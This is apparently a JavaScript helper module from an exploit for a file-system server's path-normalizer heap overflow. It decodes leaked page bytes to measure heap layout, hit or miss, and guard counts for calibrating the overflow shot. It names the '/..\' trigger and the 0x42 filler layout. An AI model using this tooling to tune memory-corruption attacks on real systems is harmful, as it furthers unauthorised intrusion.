/*
 * Decode the copy artifact the last shot leaves in the class-42 heap.
 *
 * The exploit's write is a path copy: `/..\` and then 0x42 filler up to the aim, the 18-byte
 * alias header at the aim, and a NUL that ends the copy. So the filler is a ruler laid down
 * by the shot itself: it runs from the first byte of the copy buffer to the first byte of the
 * descriptor array. Reading the pages between the two therefore measures, instead of
 * deriving, the three numbers the wave model has never read:
 *
 *   - `c`, the chunk of the buffer inside its 0x330 slab, is where the run starts;
 *   - `m`, the distance in pages between the buffer slab and the array slab, is how many
 *     pages separate them;
 *   - `d = m*0x1000 - c*0x330`, the distance the shot actually hit, follows from the two.
 *
 * On a hit the run ends exactly at the array, so the page below the array holds filler up to
 * its last byte. On a miss it ends at `aim + 0x12`, which is where the buffer was, not where
 * the array is: the same read measures a miss instead of only classifying it.
 *
 * Everything here is pure. The payload supplies page bytes; this module answers what they
 * mean, so the arithmetic is testable in Node and the read policy stays in the payload.
 */

import {ARRAY_CHUNK_BYTES, PAGE_BYTES} from "./fs-heap.mjs";

/* The byte the path normalizer pads with. HOW_IT_WORKS.md: filler (0x42). */
export const FILLER_BYTE = 0x42;
/* The four bytes that trigger the normalizer bug: `/..\`. */
export const COPY_PREFIX_BYTES = [0x2f, 0x2e, 0x2e, 0x5c];
/* Bytes of each chunk head the decoder classifies. */
const HEAD_BYTES = 8;
/* Lowest address the FS server maps; below it a word is arithmetic, not memory. */
const MIN_CANONICAL_ADDRESS = 0x100000000;
const MAX_CANONICAL_ADDRESS = 0x8000000000;

/**
 * Classify one page of the run.
 *
 * `kind` is `filler` when the whole page is filler, `buffer` when anything survives before the
 * filler suffix (the copy buffer starts there), and `none` when no filler suffix is left. A
 * page that was returned to the buddy and reused loses its suffix, so `none` is evidence the
 * artifact is gone at that depth, not evidence the shot missed.
 *
 * The copy always starts with `/..\`, so the run begins four bytes before the suffix. That
 * prefix is what makes the start exact: `chunkIndex` is the chunk the buffer was allocated in
 * and `aligned` says whether its head still reads as the copy's own first bytes. A false
 * `aligned` with a false `prefixFound` means a later request reused the chunk and wrote its
 * own head there; the free fringe behind it still names the right chunk as long as the reuse
 * stayed inside it.
 */
export function describeCopyPage(bytes, {chunkBytes = 0x330, pageBytes = PAGE_BYTES,
    filler = FILLER_BYTE} = {}) {
    if (!bytes || !bytes.length) {
        return {ok: false, reason: "empty-page"};
    }

    if (!Number.isSafeInteger(chunkBytes) || chunkBytes <= 0) {
        return {ok: false, reason: "invalid-chunk-bytes"};
    }

    const chunkCount = Math.floor(Math.min(bytes.length, pageBytes) / chunkBytes);
    const chunks = [];

    for (let index = 0; index < chunkCount; index++) {
        chunks.push({index, offset: index * chunkBytes,
            kind: classifyChunkHead(bytes, index * chunkBytes)});
    }

    const tailStart = fillerSuffixStart(bytes, filler);

    if (tailStart < 0) {
        return {ok: true, kind: "none", tailStart: -1, tailBytes: 0, runStart: -1,
            runBytes: 0, prefixFound: false, chunkIndex: -1, aligned: false, inSlab: false,
            chunkCount, chunkBytes, chunks};
    }

    const prefixFound = tailStart >= COPY_PREFIX_BYTES.length &&
        COPY_PREFIX_BYTES.every((byte, index) => bytes[tailStart - COPY_PREFIX_BYTES.length + index] === byte);
    const runStart = prefixFound ? tailStart - COPY_PREFIX_BYTES.length : tailStart;
    const chunkIndex = Math.floor(runStart / chunkBytes);

    return {ok: true, kind: tailStart === 0 ? "filler" : "buffer", tailStart,
        tailBytes: bytes.length - tailStart, runStart, runBytes: bytes.length - runStart,
        prefixFound, chunkIndex, aligned: runStart % chunkBytes === 0,
        inSlab: chunkIndex < chunkCount, chunkCount, chunkBytes, chunks};
}

/**
 * Count the filler bytes that end exactly before `end`, walking backwards.
 *
 * This is the check the page holding the array needs: the run has to arrive at the array's
 * first byte. The page cannot be decoded by its suffix like the pages below it, because the
 * array's own header sits at the end of the run.
 */
export function countFillerBefore(bytes, end, filler = FILLER_BYTE) {
    if (!bytes || !Number.isSafeInteger(end) || end <= 0 || end > bytes.length) {
        return 0;
    }

    let count = 0;

    for (let index = end - 1; index >= 0; index--) {
        if (bytes[index] !== filler) {
            break;
        }

        count++;
    }

    return count;
}

/**
 * The page distance between the two slab bases, from a measured distance.
 *
 * Inverse of the wave model's `d = m*0x1000 + k*0x600 - c*0x330`. A non-integral result means
 * the three measured numbers do not describe one shot, so the caller must not report a
 * geometry from them.
 */
export function pagesFromDistance({distance, chunkIndex, arrayChunk = 0,
    pageBytes = PAGE_BYTES, chunkBytes = 0x330, arrayChunkBytes = ARRAY_CHUNK_BYTES} = {}) {
    if (!Number.isSafeInteger(distance) || distance <= 0) {
        return {ok: false, reason: "invalid-distance"};
    }

    if (!Number.isSafeInteger(chunkIndex) || chunkIndex < 0) {
        return {ok: false, reason: "invalid-chunk-index"};
    }

    if (!Number.isSafeInteger(arrayChunk) || arrayChunk < 0) {
        return {ok: false, reason: "invalid-array-chunk"};
    }

    const pages = (distance + chunkIndex * chunkBytes - arrayChunk * arrayChunkBytes) / pageBytes;

    if (!Number.isSafeInteger(pages) || pages < 1) {
        return {ok: false, reason: "distance-not-on-the-ladder", pages};
    }

    return {ok: true, pages};
}

/**
 * Which guard counts explain a measured `(pageDistance, chunkIndex)` pair.
 *
 * One guard holds two chunks, so a dose of `2g` chunks fills `floor(2g/5)` pages of the run
 * and puts the buffer at chunk `2g mod 5`. A row matches when its chunk is the measured one;
 * its implied run is `pageDistance + carvedPages`, because the pages the dose carved are part
 * of the distance the model subtracts. The aim each row predicts is the rung a shot of that
 * dose would have fired, which is what the log of the attempt can be compared against.
 */
export function describeShotGeometry({pageDistance, chunkIndex, pageBytes = PAGE_BYTES,
    chunkBytes = 0x330, arrayChunkBytes = ARRAY_CHUNK_BYTES, arrayChunk = 0,
    chunksPerSlab = 5, maxGuards = 6} = {}) {
    if (!Number.isSafeInteger(pageDistance) || pageDistance < 1) {
        return {ok: false, reason: "invalid-page-distance"};
    }

    if (!Number.isSafeInteger(chunkIndex) || chunkIndex < 0) {
        return {ok: false, reason: "invalid-chunk-index"};
    }

    const distance = pageDistance * pageBytes + arrayChunk * arrayChunkBytes -
        chunkIndex * chunkBytes;
    const rows = [];

    for (let guardCount = 1; guardCount <= maxGuards; guardCount++) {
        const dose = guardCount * 2;
        const carvedPages = Math.floor(dose / chunksPerSlab);
        const predictedChunk = dose % chunksPerSlab;
        const runPages = pageDistance + carvedPages;

        rows.push({guardCount, dose, carvedPages, chunkIndex: predictedChunk,
            chunkMatches: predictedChunk === chunkIndex, runPages,
            aim: (runPages - carvedPages) * pageBytes + arrayChunk * arrayChunkBytes -
                predictedChunk * chunkBytes});
    }

    return {ok: true, distance, rows,
        match: rows.find(row => row.chunkMatches) || null};
}

/**
 * Where the non-filler bytes are on one page of the run.
 *
 * The copy writes filler and nothing else between its `/..\` prefix and the alias header, so
 * every run of non-filler bytes is a piece of evidence: four bytes at a chunk base are the
 * prefix, eighteen bytes ending just before a filler stretch are the header a *short* write
 * stopped on, and a longer run of text is a later request that reused the chunk. A page whose
 * last bytes are filler alone cannot tell those apart, which is exactly the ambiguity a probe
 * must not resolve by guessing.
 */
export function describeFillerMap(bytes, {filler = FILLER_BYTE, maxRanges = 8,
    bytesPerRange = 0x20} = {}) {
    if (!bytes || !bytes.length) {
        return {ok: false, reason: "empty-page"};
    }

    const ranges = [];
    let truncated = false;
    let index = 0;

    while (index < bytes.length) {
        if (bytes[index] === filler) {
            index++;
            continue;
        }

        const start = index;

        while (index < bytes.length && bytes[index] !== filler) {
            index++;
        }

        if (ranges.length === maxRanges) {
            truncated = true;
            break;
        }

        ranges.push({start, length: index - start,
            hex: hexBytes(bytes, start, Math.min(bytesPerRange, index - start))});
    }

    return {ok: true, ranges, truncated};
}

/** The compact line a run log needs for one page's filler map. */
export function formatFillerMap(map) {
    if (!map || !map.ok) {
        return "map refused: " + (map ? map.reason : "missing map");
    }

    if (!map.ranges.length) {
        return "map: page is all filler";
    }

    const parts = map.ranges.map(range => "+0x" + range.start.toString(16) + " (" +
        range.length + "B " + range.hex + ")");

    return "map: " + parts.join(" · ") + (map.truncated ? " · more" : "");
}

/** The compact line a run log needs for one page of the descent. */
export function formatCopyPage(page) {
    if (!page || !page.ok) {
        return "undecodable (" + (page ? page.reason : "missing page") + ")";
    }

    const heads = page.chunks.map(chunk => headLetter(chunk.kind)).join(" ");

    if (page.kind === "none") {
        return "kind=none · no filler suffix · heads=" + heads;
    }

    const where = page.aligned ? "chunk=" + page.chunkIndex :
        "chunk=" + page.chunkIndex + " (chunk relocated: reuse crossed the chunk)";
    const head = page.prefixFound ? "copy-prefix" : "rewritten after the copy";

    return "kind=" + page.kind + " · run=0x" + page.runBytes.toString(16) +
        " from +0x" + page.runStart.toString(16) + " · " + where + " · head=" + head +
        " · heads=" + heads;
}

/** One guard-count row, with its aim spelled out. */
export function formatShotRow(row) {
    const alignment = row.chunkMatches ? " <- matches the measured chunk" : "";

    return row.guardCount + " guards · dose " + row.dose + " chunks · carves " +
        row.carvedPages + " page(s) · c=" + row.chunkIndex + " · run " + row.runPages +
        " pages · aim 0x" + row.aim.toString(16) + alignment;
}

/** The one-line conclusion of `describeShotGeometry`. */
export function formatShotVerdict(geometry, measuredChunk) {
    if (!geometry.ok) {
        return "geometry refused: " + geometry.reason;
    }

    if (!geometry.match) {
        return "no guard count 1..6 produces c=" + measuredChunk +
            "; the artifact is not a shot this model predicts";
    }

    return "c=" + measuredChunk + " matches " + geometry.match.guardCount + " guards, so the shot " +
        "that left this run fired aim 0x" + geometry.match.aim.toString(16) +
        " on a " + geometry.match.runPages + "-page run";
}

function fillerSuffixStart(bytes, filler) {
    if (bytes[bytes.length - 1] !== filler) {
        return -1;
    }

    let index = bytes.length - 1;

    while (index >= 0 && bytes[index] === filler) {
        index--;
    }

    return index + 1;
}

function classifyChunkHead(bytes, offset) {
    if (offset + HEAD_BYTES > bytes.length) {
        return "short";
    }

    let filler = true;
    let zero = true;

    for (let index = 0; index < HEAD_BYTES; index++) {
        const byte = bytes[offset + index];

        if (byte !== FILLER_BYTE) {
            filler = false;
        }

        if (byte !== 0) {
            zero = false;
        }
    }

    if (filler) {
        return "filler";
    }

    if (zero) {
        return "zero";
    }

    if (COPY_PREFIX_BYTES.every((byte, index) => bytes[offset + index] === byte)) {
        return "copy-start";
    }

    const word = readU64(bytes, offset);

    if (word >= BigInt(MIN_CANONICAL_ADDRESS) && word < BigInt(MAX_CANONICAL_ADDRESS)) {
        return "pointer";
    }

    return "data";
}

function headLetter(kind) {
    switch (kind) {
        case "filler":
            return "B";
        case "copy-start":
            return "C";
        case "pointer":
            return "P";
        case "zero":
            return "0";
        default:
            return "?";
    }
}

function readU64(bytes, offset) {
    let word = 0n;

    for (let index = 7; index >= 0; index--) {
        word = (word << 8n) | BigInt(bytes[offset + index] & 0xFF);
    }

    return word;
}

function hexBytes(bytes, offset, length) {
    let text = "";

    for (let index = 0; index < length; index++) {
        text += (bytes[offset + index] & 0xFF).toString(16).padStart(2, "0");
    }

    return text;
}
